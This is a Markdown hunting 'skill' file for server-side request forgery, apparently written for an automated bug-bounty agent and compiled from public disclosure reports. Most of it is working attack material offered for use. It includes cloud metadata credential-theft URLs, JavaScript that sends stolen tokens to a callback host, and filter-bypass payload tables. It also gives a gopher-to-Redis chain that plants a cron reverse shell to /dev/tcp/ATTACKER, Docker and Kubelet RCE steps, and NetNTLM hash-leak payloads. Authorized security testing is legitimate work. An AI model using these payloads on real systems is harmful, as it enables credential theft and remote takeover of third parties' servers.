---
name: hunt-ssrf
description: Hunting skill for ssrf vulnerabilities. Built from 41 public bug bounty reports including AWS metadata SSRF (HackerOne $25k Analytics PDF, Shopify Exchange $25k, Capital One 106M-record breach, Dropbox/HelloSign $4,913), GCP metadata SSRF (Snapchat $4k), Azure IMDS SSRF (Azure DevOps $15k chain, ChatGPT Custom Actions MSRC), DNS rebinding SSRF (Concrete CMS, GitLab UrlBlocker), gopher-protocol-to-Redis-RCE (Yahoo Mail $15k), link-preview SSRF (Reddit Matrix $6k), and headless-browser PDF-generator SSRF chains. Use when hunting SSRF on any target — OOB Collaborator confirmation mandatory for blind cases.
sources: github, hackerone_public, portswigger_research, binarysecurity_research, orange_tsai, assetnote
report_count: 41
---

## Crown Jewel Targets

SSRF is highest-value when the target runs on cloud infrastructure (AWS, GCP, Azure) where metadata services expose credentials, or when the server sits inside a complex internal network (Kubernetes clusters, microservice meshes, internal APIs). Priority targets:

- **Cloud-hosted SaaS products** (GCP metadata at `169.254.169.254` or `metadata.google.internal`, AWS IMDSv1)
- **Kubernetes/orchestration platforms** — aggregated API servers, metrics-server, kubelet endpoints expose privileged cluster operations
- **Internal developer tooling** — CI/CD, workflow orchestration (Flyte, Argo), admin panels not exposed externally
- **Link preview / URL fetching features** — Reddit-style preview APIs, Slack-style unfurling, media processors
- **Dataset/file import pipelines** — anything that fetches remote URLs on behalf of a user
- **Enterprise self-hosted software** (GitHub Enterprise, GitLab) — SSRF frequently chains to RCE via internal services

Payouts are highest when SSRF reaches: cloud credentials → account takeover, internal admin APIs → data exfil, or chains to RCE.

---

## OOB-Or-It-Didn't-Happen Gate (Read First)

**Claims of blind SSRF require an out-of-band (OOB) confirmation. Always. No exceptions.**

OOB means: a Burp Collaborator domain, an `interactsh-client` listener, a canarytoken, or any DNS+HTTP receiver you control that confirms the server actually made an outbound network connection on your behalf.

### What is NOT confirmation of SSRF

- The server **echoing your URL back in an error message**. Example: `"The Web application at http://evil.example.com/x could not be found"` — this is the server formatting your input into an error string, NOT making an outbound HTTP request. The error came from string formatting, not from network failure.
- The server returning a different status code for an external URL vs `localhost`. Different error responses can come from URL-scheme validators, not from actual fetching.
- A delayed response when the URL is sent. Delay can come from DNS resolution attempts within the parser, not from completed HTTP fetches.

### What IS confirmation of SSRF

- A DNS lookup for your unique Collaborator subdomain appears in the OOB listener.
- An HTTP request to your Collaborator HTTP endpoint with the server's source IP and User-Agent.
- For SSRF in JavaScript-execution contexts (PDF renderers, headless browsers), a fetch from the server to your callback URL.

### Default workflow

1. **Plant the Collaborator payload first.** Sub-tagging (`dlsrcurl.<collab>`,
   `import.<collab>`) only works if your listener actually reports the queried
   subdomain back to you — **verify that before relying on it.** Burp's
   `get_collaborator_interactions` keys results by **payload ID, not by subdomain**,
   so several sub-tags generated from one payload are indistinguishable in the
   output. When that is the case, **generate a fresh payload per candidate
   parameter** and send exactly one request per payload.
2. **Send the request** to the target endpoint.
3. **Wait 30–120 seconds**, then poll the OOB listener.
4. **Only after a confirmed callback** do you claim SSRF.
5. If zero callbacks across all sub-tagged sinks: SSRF claims must be retracted, even if error messages echo URLs.

**Lesson from a authorized engagement:** SharePoint's `/_layouts/15/download.aspx?SourceUrl=` returned 500 with the title `"The Web application at <attacker-URL> could not be found"`. Initial scan flagged this as SSRF (server clearly processed the URL). 38 Collaborator-tagged payloads across 12+ URL-accepting parameters yielded **zero DNS or HTTP interactions**. The "echo" was client-side error-string formatting; the server never made an outbound HTTP request. The path is actually an SP-internal `SPFile`/`SPWebApplication` resolver, not a generic URL fetcher. Reporting this as SSRF would have been N/A'd at triage.

### Attribute the callback to ONE parameter before reporting

A callback proves the server made a request. It does **not** tell you which
parameter caused it, and the fix depends entirely on that.

```
BAD   — four candidate fields, one payload, fired in one batch
        -> callbacks arrive, attribution impossible, retest required

GOOD  — fresh payload per field, one request each, poll between
        url      -> callbacks    <- this is the sink
        apiUrl   -> none
        endpoint -> none
        target   -> none
```

**Run the negative control.** A parameter that produces *no* callback is evidence,
and it belongs in the report — it is what lets the client fix the right field
instead of allowlisting the wrong one.

**Lesson from an authorized engagement.** A server-side request-forwarding endpoint
accepted both `url` and `apiUrl`. The application's own stored config used `apiUrl`,
so that was the obvious suspect — but `apiUrl` was inert and **`url` was the live
sink**.
Batch-firing both had produced callbacks with no attribution; only per-payload
isolation identified the real parameter. A report naming `apiUrl` would have sent
the client to patch a field that does nothing.

### Blind vs full-read — establish which before scoring

After a callback confirms the request leaves the server, **check whether the
upstream response body is returned to you.** These are different findings:

- **Blind** (callback only, no body): on the never-submit list standalone. Needs an
  internal service reached, or data returned, to be reportable.
- **Full-read** (upstream body in the response): substantially higher severity —
  read arbitrary internal endpoints directly.

```bash
# one request settles it: fetch something with a known, recognisable body
-d '{"url":"https://example.com/"}'
# {"statusCode":200,"data":"<!doctype html>...<title>Example Domain</title>..."}
#                          ^ body returned = full-read, not blind
```

Also body-diff a known-internal target against a known-external one. A **distinct
status** on a link-local address (e.g. `401` from `169.254.169.254` where every
other target returns `200`) is the metadata service answering — that proves reach
to a non-internet-routable address, which a status code alone otherwise cannot.


---

## Attack Surface Signals

### URL Patterns to Hunt
```
/api/*/preview
/api/*/fetch
/api/*/import
/api/*/webhook
/api/*/proxy
/api/*/render
/api/*/link
/api/*/screenshot
/api/*/export
/api/*/validate
?url=
?uri=
?endpoint=
?redirect=
?src=
?source=
?feed=
?host=
?target=
?dest=
?file=
?path=
?callback=
?image=
?load=
?fetch=
```

### JS Patterns (in client-side code)
```javascript
// Look for these in JS bundles
fetch(userInput)
axios.get(params.url)
XMLHttpRequest + variable URL
url: req.body.url
src: params.source
href: query.endpoint
```

### Response Header Signals
```
X-Forwarded-For headers echoed back
Server: internal-service
Via: 1.1 internal-proxy
X-Cache headers revealing internal hostnames
```

### Tech Stack Signals
- **Kubernetes** — any public-facing aggregated API, metrics endpoints
- **GCP** — any service fetching URLs that runs on Compute Engine/GKE
- **Node.js/Python** with URL-fetching libraries (`requests`, `node-fetch`, `axios`)
- **Headless browsers** (Puppeteer, PhantomJS) used for screenshots/PDF — extremely high value
- **XML/DSPL/CSV import features** — XXE-style SSRF vector
- **OAuth/webhook registration** endpoints

---

## Step-by-Step Hunting Methodology

1. **Map all URL-input parameters** across the target: spider JS files for fetch calls, check all API docs, look for file-import, link-preview, webhook, image-proxy, and redirect features.

2. **Set up an out-of-band detection server** using Burp Collaborator, interactsh, or `https://canarytokens.org` — you need a unique per-test DNS/HTTP callback domain.

3. **Send your callback URL as the parameter value first** (blind SSRF check before anything else):
   ```
   url=https://YOUR.interactsh.com/test
   ```
   Confirm the server makes an outbound connection. This proves execution before attempting internal targets.

4. **Test internal cloud metadata endpoints**:
   - GCP: `http://metadata.google.internal/computeMetadata/v1/`
   - AWS: `http://169.254.169.254/latest/meta-data/`
   - Azure: `http://169.254.169.254/metadata/instance`

5. **Test localhost and common internal ports**:
   ```
   http://localhost/
   http://127.0.0.1:8080/
   http://127.0.0.1:6443/  (Kubernetes API)
   http://127.0.0.1:2379/  (etcd)
   http://127.0.0.1:9090/  (Prometheus)
   http://127.0.0.1:9200/  (Elasticsearch)
   ```

6. **Check for redirect-based SSRF** — if the endpoint validates the initial URL but follows 30x redirects, host a redirect server pointing to internal addresses. Kubernetes report (Report 3) was specifically triggered by hijacked API servers returning 30x responses.

7. **Test JavaScript-execution contexts** (headless browsers, PDF renderers):
   - Inject `<script>` tags that make `XMLHttpRequest` or `fetch()` calls to internal services
   - Exfil via DNS: encode response data in subdomain of your callback domain

8. **Enumerate the internal network** using timing differences and error message variations:
   - Port scan via response time (`connection refused` vs timeout)
   - Check error messages for hostname/IP leakage

9. **Chain findings** — if you have SSRF to internal services, look for:
   - Unauthenticated admin endpoints
   - Redis, memcached (protocol smuggling)
   - Internal OAuth token endpoints
   - SSRF → CSRF → RCE (GitHub Enterprise pattern)

10. **Document the full chain** with screenshots of each hop before reporting.

---

## Payload & Detection Patterns

### Basic Out-of-Band Detection
```bash
# Using interactsh-client
interactsh-client -v

# Test parameter
curl -s "https://target.com/api/preview?url=https://YOUR_ID.oast.pro"

# With common headers that might unlock SSRF
curl -s "https://target.com/api/fetch" \
  -H "Content-Type: application/json" \
  -d '{"url":"https://YOUR_ID.oast.pro"}'
```

### Cloud Metadata Payloads
Canonical endpoints, required headers, and the ECS task-credential path live in the
**Cloud Metadata (grab credentials — the crown jewel)** table below. Kubernetes SA creds via
`file:///var/run/secrets/kubernetes.io/serviceaccount/token` (and `.../ca.crt`).

### Localhost/Internal Port Payloads
Canonical internal-service port list is the **Internal HTTP services to probe post-SSRF** table
below (Consul, Docker, Kubelet, Elasticsearch, Jenkins, WebLogic, GitLab redis-exporter, k8s
`:6443`/`:10250`/etcd `:2379`).

### Redirect-Based SSRF (when direct is blocked)
```python
# Simple Python redirect server
from http.server import HTTPServer, BaseHTTPRequestHandler

class Redirect(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(301)
        self.send_header('Location', 'http://169.254.169.254/latest/meta-data/')
        self.end_headers()

HTTPServer(('0.0.0.0', 8080), Redirect).serve_forever()
```

### JavaScript-Based SSRF (headless browser contexts)
```javascript
// Exfil via fetch
fetch('http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token', {
  headers: {'Metadata-Flavor': 'Google'}
}).then(r=>r.text()).then(d=>{
  fetch('https://YOUR.callback.com/?d='+btoa(d))
})

// DNS exfil for blind contexts
var x = new XMLHttpRequest();
x.open('GET','http://169.254.169.254/latest/meta-data/');
x.send();
x.onload = function(){
  var img = new Image();
  img.src = 'https://'+btoa(x.responseText.substring(0,50))+'.YOUR.callback.com';
}
```

### Grep Patterns for Source Code Review
```bash
# Find URL fetch operations
grep -rE "(fetch|curl|urllib|requests\.get|http\.get|axios\.get)\s*\(" --include="*.py" --include="*.js" --include="*.go"

# Find URL parameters being passed to HTTP clients
grep -rE "(url|uri|endpoint|redirect|src|source)\s*=\s*req\.(query|body|params)" --include="*.js"

# Find redirect following
grep -rE "(follow_redirects|allow_redirects|followRedirects)\s*=\s*[Tt]rue"
```

### ffuf Parameter Discovery
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -u "https://target.com/api/endpoint?FUZZ=https://YOUR.callback.com" \
  -fs 0 -mc all
```

---

## Common Root Causes

1. **"The user said it was safe"** — Developers trust user-supplied URLs for fetching remote resources (link previews, thumbnails, webhooks) without validating the destination. The feature is legitimate; the missing validation is the bug.

2. **Allowlist bypass via redirects** — Developers validate the initial URL against an allowlist but configure HTTP clients to follow redirects automatically. An attacker's server on the allowlist redirects to an internal address.

3. **Aggregated/proxy API trust** — Kubernetes-style architectures where an API aggregation layer blindly proxies 30x responses from registered extension servers. Compromising a single extension server gives SSRF into the core API.

4. **Server-side rendering without sandboxing** — Headless browser features (PDF generation, link preview screenshots) execute attacker-controlled JavaScript in a network-privileged context with access to metadata services.

5. **XML/DSPL/file parsers fetching external entities** — Import features that parse structured files (XML, DSPL, CSV with remote schemas) fetch attacker-controlled URLs, often with no URL validation at all.

6. **Internal hostname leakage via response differences** — Services return different error messages, timing, or response sizes for internal vs. external hosts, enabling blind enumeration even when content isn't returned.

7. **IMDSv1 still enabled** — Cloud deployments that haven't migrated to IMDSv2 (AWS) or haven't required the `Metadata-Flavor` header (GCP) allow unauthenticated credential access from any SSRF.

---

## Bypass Techniques

For loopback/IP-encoding/parser-confusion/redirect/DNS-rebind/scheme-quirk tiers against
`127.0.0.1` / `169.254.169.254`, use the canonical **Filter-Bypass Arsenal** table below. The
subsections here are the classes that table does not cover.

### App-layer input-encoding bypass (filter sees one thing, fetcher another)
When the endpoint takes the target URL **wrapped/encoded** — a base64 blob in the path, a
double-encoded param, a JSON-nested value — the front-end WAF/allowlist inspects the *raw*
input while the backend **decodes it before fetching**. Encode the internal target so the
filter never sees `169.254` / `localhost` in clear:
```
# target URL base64'd into a path segment the app decodes, then fetches
GET /proxy/aHR0cDovLzE2OS4yNTQuMTY5LjI1NC8=/x.js   # = http://169.254.169.254/  (disclosed: reports/1189367)
# double-URL-encode the host so one decode pass survives the filter
url=http%253A%252F%252F169.254.169.254%252F
```
Always test whether the parameter is decoded once, twice, or base64'd before the fetch — the number of decode passes is the bug.

### Path-normalization / semicolon bypass (front-end filter vs origin path)
A front-end that blocks `url=` to internal hosts can be skipped when the origin re-normalizes
path segments the edge left intact — inject `;/`, `/../`, or matrix-param segments so the edge
routes it as benign but the origin resolves the SSRF fetch:
```
GET /;/;/resource/md/get/url?url=http://oast.example/   # edge ignores, origin fetches (disclosed: reports/2035332)
```
Full-read SSRF via this path-confusion reaches cloud-credential endpoints the direct `url=` param blocked.

(Scheme-only loose-parser forms `http://169.254.169.254:80@evil.com/` and `//169.254.169.254/`,
TOCTOU/0-TTL DNS-rebind, and blind-response reading are in the Filter-Bypass Arsenal and the
side-channel oracle section below — not repeated here.)

---

## Gate 0 Validation

Before writing the report, confirm all three:

1. **What can the attacker DO right now?**
   - Can you retrieve a response proving internal network access? (Show the metadata token, internal API response, or confirmed DNS callback)
   - If blind: can you demonstrate port differentiation or confirmed OOB callback tied to a specific internal address?
   - "The server makes a request" alone is insufficient — show *where* it goes and *what comes back*.

2. **What does the victim LOSE?**
   - Cloud credentials (IAM tokens) → full cloud account compromise?
   - Internal service data (user PII, secrets, API keys)?
   - Ability to pivot to RCE via internal admin service?
   - If the answer is only "the server fetches my URL," severity is low — quantify the actual reachable blast radius.

3. **Can it be reproduced in 10 minutes from scratch?**
   - Is the vulnerable endpoint still live and the parameter still present?
   - Does your callback server show the hit reliably (not intermittently)?
   - Can a second person follow your steps without prior knowledge and get the same result?
   - If reproduction requires specific timing, tokens, or luck — resolve the flakiness before submitting.

---

## Real Impact Examples

### Scenario A: Cloud Credential Exfiltration via Link Preview (Snapchat/GCP Pattern)
A public-facing "link preview" API accepted a `url` parameter and fetched the target server-side to generate thumbnail content. The feature ran on GCP Compute Engine with IMDSv1 enabled and no `Metadata-Flavor` header enforcement on the server side. By supplying `url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`, the attacker received a valid OAuth2 access token for the instance's service account. The token granted access to internal GCP project resources including storage buckets containing user data. The attacker used JavaScript execution within a headless rendering context to exfiltrate the token via DNS-encoded subdomains, bypassing response body restrictions.

### Scenario B: Kubernetes API Compromise via Hijacked Aggregated Server (Kubernetes Pattern)
An attacker who could register a Kubernetes API extension server (metrics-server equivalent) returned `302 Location: http://127.0.0.1:6443/api/v1/secrets` responses to the aggregation layer. Because the aggregation proxy followed redirects automatically without re-validating the destination against the internal network blocklist, the redirect caused the aggregation layer itself (running with elevated cluster credentials) to fetch internal Kubernetes API secrets and return them in the response. This effectively allowed an attacker with limited API registration privileges to escalate to full cluster secret read access — a critical privilege escalation via SSRF chained through trusted infrastructure components.

---

## Disclosed Report Citations (Backfill +6 — 2018-2024)

The following real, verified bug-bounty / coordinated-disclosure cases extend this skill. Cloud-metadata SSRFs across all three providers, DNS rebinding, gopher-to-Redis-RCE, link-preview SSRF, and headless-browser/PDF-generator chains are all represented.

1. **HackerOne — SSRF in Analytics Reports (PDF generator → AWS metadata)** ([H1 #2262382](https://hackerone.com/reports/2262382) · [Writeup](https://osintteam.blog/25-000-ssrf-in-hackerones-analytics-reports-b9a5b3aa3d6e))
    - Subclass: headless-browser SSRF (PDF generator) → AWS metadata SSRF (IMDSv1)
    - Payload: injected `<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">` into a template element rendered server-side; backend Ruby loop rendered the untrusted template HTML into PDF, reflecting IMDS response inside the rendered PDF / error message
    - Root cause: unsanitised user-controlled template fragment reflected in PDF rendering pipeline; no IMDSv2 enforcement
    - Year: 2023 — **$25,000** (CVSS 10.0 Critical)

2. **Shopify Exchange — SSRF in screenshot service → GCP metadata → container root** ([H1 #341876](https://hackerone.com/reports/341876))
    - Subclass: GCP metadata SSRF → SSRF-to-RCE chain
    - Payload: created store on partners.shopify.com, edited `password.liquid` template to embed a request to `http://metadata.google.internal/computeMetadata/v1/` with `Metadata-Flavor: Google`, then triggered the Exchange screenshotting service to render the template server-side
    - Root cause: screenshotter fetched user-controlled template with no metadata-host blocklist and no metadata-concealment proxy
    - Year: 2018 — **$25,000** (canonical headless-browser → metadata)

3. **Concrete CMS — SSRF mitigation bypass via DNS rebinding → AWS IAM keys** ([H1 #1369312](https://hackerone.com/reports/1369312))
    - Subclass: DNS rebinding SSRF → AWS metadata SSRF (IMDSv1)
    - Payload: file-upload-from-URL feature; attacker DNS server alternated `A` records between `1.2.3.4` (public) and `169.254.169.254`; needed 2-3 requests to win the race between validation and fetch; final request retrieved IAM role credentials
    - Root cause: validated hostname by resolving once; download path re-resolved DNS without pinning the validated IP
    - Year: 2021 — fixed in 8.5.7 / 9.0.1

4. **Yahoo Mail — Blind SSRF → Gopher → Redis RCE** ([Writeup](https://sirleeroyjenkins.medium.com/just-gopher-it-escalating-a-blind-ssrf-to-rce-for-15k-f5329a974530))
    - Subclass: gopher protocol abuse → Redis SSRF → SSRF-to-RCE chain (payload/chain in the canonical **gopher chains** table below)
    - Root cause: gopher scheme not blocklisted; internal Redis unauthenticated on default port; SSRF target accepted 302 redirect from attacker host to `gopher://`
    - Year: 2020 — **$15,000**

5. **Reddit Matrix — Blind SSRF in `preview_url` API** ([H1 #1960765](https://hackerone.com/reports/1960765))
    - Subclass: link-preview SSRF (blind, internal port-scan via timing/response codes)
    - Payload: `GET https://matrix.redditspace.com/_matrix/media/r0/preview_url/?url=http://10.0.0.0:80/` — varied internal IPs/ports; service names and IPs leaked through response differences before the fix
    - Root cause: link-preview fetcher did not reject RFC1918 / link-local destinations; allowlist-by-scheme only
    - Year: 2023 — **$6,000**

6. **Azure DevOps — SSRF in Service Hooks + DNS rebinding bypass in endpointproxy** ([Binary Security writeup](https://www.binarysecurity.no/posts/2025/01/finding-ssrfs-in-devops))
    - Subclass: webhook URL field SSRF + DNS rebinding SSRF → Azure IMDS / managed identity
    - Payload: configured service-hook webhook URL or `endpointproxy` URL parameter to attacker rebinding host; second resolution returned `169.254.169.254`; chained CRLF injection to set required `Metadata: true` header for Azure IMDS
    - Root cause: validation-then-fetch with separate DNS lookups; CRLF in URL path injected headers needed by Azure IMDS
    - Year: 2023-2024 — **$15,000 total** across 3 reports

---

## Related Skills & Chains

- **`cloud-iam-deep`** — SSRF is the canonical entry to cloud metadata service. Chain primitive: SSRF → IMDSv1 token theft → `cloud-iam-deep` privilege escalation reaches `iam:CreateUser` / `sts:AssumeRole` on cross-account roles.
- **`hunt-llm-ai`** — LLMs with fetch_url tools become SSRF proxies bypassing network egress controls. Chain primitive: LLM tool-use (fetch_url) + SSRF → attacker URL exfils chat history and IMDS token from the LLM container.
- **`hunt-rce`** — Internal Redis/Memcached are unauthenticated by default and reachable via gopher://. Chain primitive: SSRF + Gopher → internal Redis `CONFIG SET dir` + RCE via cron / SSH authorized_keys write.
- **`hunt-cloud-misconfig`** — Internal-only buckets/APIs become reachable through SSRF egress. Chain primitive: SSRF + DNS rebinding → SSRF-protected-endpoint bypass → internal /admin or private S3 bucket read.
- **`security-arsenal`** — Load the SSRF IP Bypass Table (11 techniques: decimal IP, IPv6 mapped, octal, suffix dot, DNS rebinding, redirect chain, etc.) before testing filters.
- **`triage-validation`** — Apply the OOB-Or-It-Didn't-Happen gate: every blind SSRF claim requires a Burp Collaborator hit with a unique marker before report submission.
## PortSwigger gap-fill (2026-09-05)
**SSRF via the Referer header** — analytics / link-preview / server-side rendering software that
fetches the `Referer` URL server-side. Set `Referer: http://169.254.169.254/latest/meta-data/` (or an
internal host / OOB canary) and watch for the server-side fetch. Often missed because the param isn't
an obvious `url=`.


---

## Filter-Bypass Arsenal (tiered — try cheap → exotic)

Confirm every bypass with an **OOB callback** (see gate above). Targeting `127.0.0.1` / `169.254.169.254`:

| Tier | Technique | Payloads |
|---|---|---|
| 1 localhost forms | loopback aliases | `http://127.0.0.1/` · `http://localhost/` · `http://0.0.0.0/` · `http://127.1/` · `http://[::1]/` · `http://[::ffff:127.0.0.1]/` |
| 2 IP encoding | decimal/octal/hex/mixed | `http://2130706433/` · `http://0x7f000001/` · `http://0177.0.0.1/` · `http://0x7f.0.0.1/` · `http://127.0.0.1.nip.io/` · `http://127.0.0.1.xip.io/` |
| 3 parser confusion (Orange Tsai) | URL-parser vs requester disagree | `http://evil.{OOB}\@127.0.0.1/` · `http://127.0.0.1#@evil.{OOB}/` · `http://foo@127.0.0.1@evil.{OOB}/` · `http://127.0.0.1%2f%2f@evil.{OOB}/` · enclosed-alphanumerics `http://①②⑦.⓪.⓪.①/` |
| 4 redirect | your server 302→internal | host a `302 Location: http://169.254.169.254/…` (tools: `r3dir`, `nip.io`) — beats allowlists that only check the *first* URL |
| 5 DNS rebinding | TOCTOU on resolve | `http://<rebinder>.rebind.network/` (resolves public → re-resolves to 127.0.0.1 between check and fetch) |
| 6 scheme/lib quirks | PHP `filter_var`, JAR, dict | `0://evil.{OOB}` · `jar:http://127.0.0.1!/` · bypass `filter_var()` with `http://０.０.０.０` fullwidth |

## Cloud Metadata (grab credentials — the crown jewel)

| Cloud | Endpoint | Note |
|---|---|---|
| AWS | `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>` | IMDSv1 = plain GET. **IMDSv2 needs a PUT-token header** — blind GET-only SSRF usually can't, *unless* you control a header or chain a request-smuggling/redirect. |
| AWS ECS | `http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}` | task-role creds; relative URI comes from the container env var |
| GCP | `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` | requires header `Metadata-Flavor: Google` (need header control / gopher) |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | requires header `Metadata: true` |
| K8s | `https://kubernetes.default.svc/`, kubelet `https://<node>:10250/pods`, etcd `:2379` | SA token at `/var/run/secrets/...` via `file://` |

## Blind SSRF → internal-service RCE (gopher chains — Assetnote)

If the sink speaks arbitrary bytes (gopher/dict), pivot to internal daemons. Generate payloads with **`Gopherus`** / **`SSRFmap`**. If `gopher://` is deny-listed but `git://` is allowed, the git smart-protocol carries the same CRLF-separated Redis commands: `git://[0:0:0:0:0:ffff:127.0.0.1]:6379/%0D%0A multi %0D%0A sadd … %0D%0A exec %0D%0A/x.git` → then the usual `config set dir` → cron/SSH-key RCE. Add `git` to the scheme fuzz list alongside gopher/dict/file.

| Service | Port | Chain → impact |
|---|---|---|
| **Redis** | 6379 | `gopher://127.0.0.1:6379/_` + RESP `flushall` → `config set dir /var/spool/cron` → `set x "\n* * * * * bash -i >& /dev/tcp/ATTACKER/443 0>&1\n"` → `config set dbfilename root` → `save` ⇒ **RCE** (also SSH-key / webshell variants) |
| **Memcached** | 11211 | `gopher://…:11211/_` set serialized object ⇒ RCE via app deserialization |
| **FastCGI / PHP-FPM** | 9000 | `SCRIPT_FILENAME` + `auto_prepend_file` + `allow_url_include` ⇒ **RCE** |
| **Tomcat** | 8080/8443 | gopher WAR deploy (`gopher-tomcat-deployer`, Tomcat 6) ⇒ RCE |
| **Java RMI** | 1099/1098/4444 | `rmg serial … CommonsCollections6 'cmd' --ssrf --gopher` (ysoserial gadget) ⇒ **RCE** |

## Internal HTTP services to probe post-SSRF (even GET-only)

| Service | Port | Probe → impact |
|---|---|---|
| Consul | 8500 | `/v1/agent/self`, `/v1/kv/?recurse` ⇒ config/secrets, service pivot |
| Docker API | 2375 | `POST /containers/create` + bind-mount `/` ⇒ **host RCE** |
| Kubelet | 10250 | `/pods`, `/run/<ns>/<pod>/<container>` ⇒ in-cluster RCE |
| Elasticsearch | 9200 | `/_cluster/health`, `/_search` ⇒ data read |
| Jenkins | 8080 | script console / groovy ⇒ RCE |
| Confluence/Jira | 8080 | `iconUriServlet` **CVE-2017-9506** `/plugins/servlet/oauth/users/icon-uri?consumerUri=` ⇒ SSRF canary |
| WebLogic | 7001 | `SearchPublicRegistries.jsp?operator=` ⇒ SSRF canary |
| GitLab redis-exporter | 9121 | `/scrape?target=redis://internal:6379` ⇒ exfil |

## Tools
`interactsh` / Burp Collaborator (OOB), `SSRFmap` (fuzz+exploit), `Gopherus` (gopher RCE payloads), `assetnote/surf` (viable-candidate finder), `ipfuscator` (IP encodings), `r3dir` (redirect-bypass service), `See-SURF` (param discovery).

## Machine-readable payload/detector block (consumed by the specialist runner)

```yaml
class: ssrf
oob_required: true            # blind SSRF is only CONFIRMED by an OOB callback
detect:
  canary: "http://ssrf-{id}.{OOB}/"     # unique per param; DNS+HTTP listener
  confirm: oob-callback                 # DNS or HTTP hit from target IP = CONFIRMED
bypass_tiers:
  localhost:   ["http://127.0.0.1/","http://localhost/","http://0.0.0.0/","http://127.1/","http://[::1]/"]
  encoded_ip:  ["http://2130706433/","http://0x7f000001/","http://0177.0.0.1/","http://127.0.0.1.nip.io/"]
  parser_conf: ["http://evil.{OOB}\\@127.0.0.1/","http://127.0.0.1#@evil.{OOB}/","http://foo@127.0.0.1@evil.{OOB}/"]
  redirect:    "host 302 -> http://169.254.169.254/latest/meta-data/"
  dns_rebind:  "http://{rebinder}/"
cloud_metadata:
  aws:   "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
  gcp:   {url: "http://metadata.google.internal/computeMetadata/v1/", header: "Metadata-Flavor: Google"}
  azure: {url: "http://169.254.169.254/metadata/instance?api-version=2021-02-01", header: "Metadata: true"}
schemes: [gopher, dict, file, ldap, sftp, tftp, git]   # git:// carries CRLF Redis cmds when gopher blocked
gopher_rce: {redis: 6379, memcached: 11211, fastcgi: 9000, tomcat: 8080, java_rmi: 1099}
internal_http: {consul: 8500, docker: 2375, kubelet: 10250, elasticsearch: 9200, jenkins: 8080, weblogic: 7001}
detectors:
  - signal: oob_dns_or_http_callback        => CONFIRMED blind SSRF
  - signal: aws_iam_credentials_json         => CRITICAL (IMDS creds leaked)
  - signal: "redis +PONG / consul members / docker version json"  => internal service reachable
  - signal: "etc/passwd via file://"         => local file read
tools: [interactsh, SSRFmap, Gopherus, assetnote/surf, ipfuscator, r3dir]
```

## References (2017–2025)
- Orange Tsai — *A New Era of SSRF: Exploiting URL Parsers* (DEF CON 25 / Black Hat USA 2017) — parser-vs-requester confusion, GitHub Enterprise RCE.
- Assetnote — *blind-ssrf-chains* (gopher→Redis/Memcache/FastCGI/Tomcat/RMI; internal-service canaries).
- PortSwigger Web Security Academy — SSRF (filter bypass, blind, cloud).
- PayloadsAllTheThings — Server Side Request Forgery (full bypass + scheme reference).
- HackTricks — `pentesting-web/ssrf-server-side-request-forgery/` (cloud-ssrf, vulnerable-platforms).

---

## Techniques From Disclosed Paid Reports (HackerOne)

New material (2024–2025 disclosures). These do **not** repeat the Orange-Tsai single-parser,
IPv6-mapped, encoded-IP, DNS-rebind, redirect, or gopher material above — only what those miss.

### 1. URL-parser *differential* — validation library ≠ fetch library
The most under-tested SSRF class. Code validates the host with parser **A**, then hands the
*original string* to an HTTP client that re-parses with parser **B**. When A and B disagree on
where the host ends, the allowlist passes but the request lands elsewhere. Distinct from
single-parser Orange-Tsai quirks: here two real parsers in the same stack disagree.
- **Python `urllib` (validate) vs `urllib3`/`requests` (dispatch):** Weblate `wlc`
  `normalize_request_url` checked origin with urllib, but `requests` dispatched via urllib3's
  parser. An attacker server returns a crafted URL that passes the origin check yet fetches an
  arbitrary host. [reports/3887969]
- **Node `undici.request` pathname override (CVE-2022-35949):** an absolute or protocol-relative
  URL in the `path`/`pathname` option overrides the configured origin —
  `undici.request('http://trusted',{path:'http://169.254.169.254/latest/meta-data/'})` hits IMDS.
  [reports/1663788]
- **curl `CVE-2022-27780`:** a percent-encoded path separator (`%2f`/`%5c`) inside the *host* of a
  proxy string; curl URL-decodes the host, changing the effective target past the filter.
  [reports/1553841]
- **libuv `getaddrinfo` truncation:** hostnames truncated to 256 chars before `getaddrinfo`; pad a
  benign host past 256 bytes so the suffix is cut and resolution lands on an attacker/internal host
  (also legitimised `0x00007f000001`-style numeric forms). [reports/2429894] ($4,860)
- **Whitelist parsed as credential host:** backend treated the allowlisted host as the *userinfo*
  part, routing to whatever sits before `\` — `http://allowed.com\@internal/` reached internal
  hosts. [reports/1747596]

Test: for every allowlisted-fetch endpoint send `//169.254.169.254/`, `http://allowed#@internal/`,
`http://allowed\@internal/`, a `%2f`-in-host proxy value, and an over-256-char host — then confirm
**with an OOB callback which host the fetch actually hit**. Fuzz how many decode passes the input
survives.

### 2. NAT64 / rare IPv6 prefixes the blocklist forgot
`ssrf_filter` 1.3.0 treated the NAT64 local-use prefix `64:ff9b:1::/48` as public. Where the
deployment has NAT64 routing (IPv6-only subnets, many modern cloud VPCs), an address under the
well-known NAT64 prefix `64:ff9b::/96` maps straight onto an IPv4 target the filter never blocked.
[reports/3634400]
- Embed the IPv4 target in the low 32 bits: `169.254.169.254` → `http://[64:ff9b::a9fe:a9fe]/`
  (and `64:ff9b:1::/48` local-use variants). Try these whenever `[::ffff:…]` mapped forms are blocked.

### 3. Windows UNC path → NetNTLM hash leak (CVE-2024-38472)
On Windows, an SSRF that reaches a `file://` or UNC path makes the server authenticate to *your*
SMB server, leaking the machine/service-account NetNTLM hash — crack offline or relay. Apache HTTP
Server on Windows was the canonical case. [reports/2585385] ($4,920)
- Payloads: `\\<OOB-host>\x`, `file:////<OOB-host>/x`, or any `url=`/path that a downstream
  RewriteRule/proxy rewrites into a UNC. Run `responder` or `impacket-smbserver` as the OOB
  listener instead of an HTTP canary — the confirmation is an inbound SMB auth, not a DNS/HTTP hit.

### 4. Trailing-dot FQDN defeats string deny-lists
Smokescreen's domain deny-list was bypassed by appending a dot — `internal-host.` is the same host
to the resolver but a string mismatch to the deny-list. [reports/1410214]
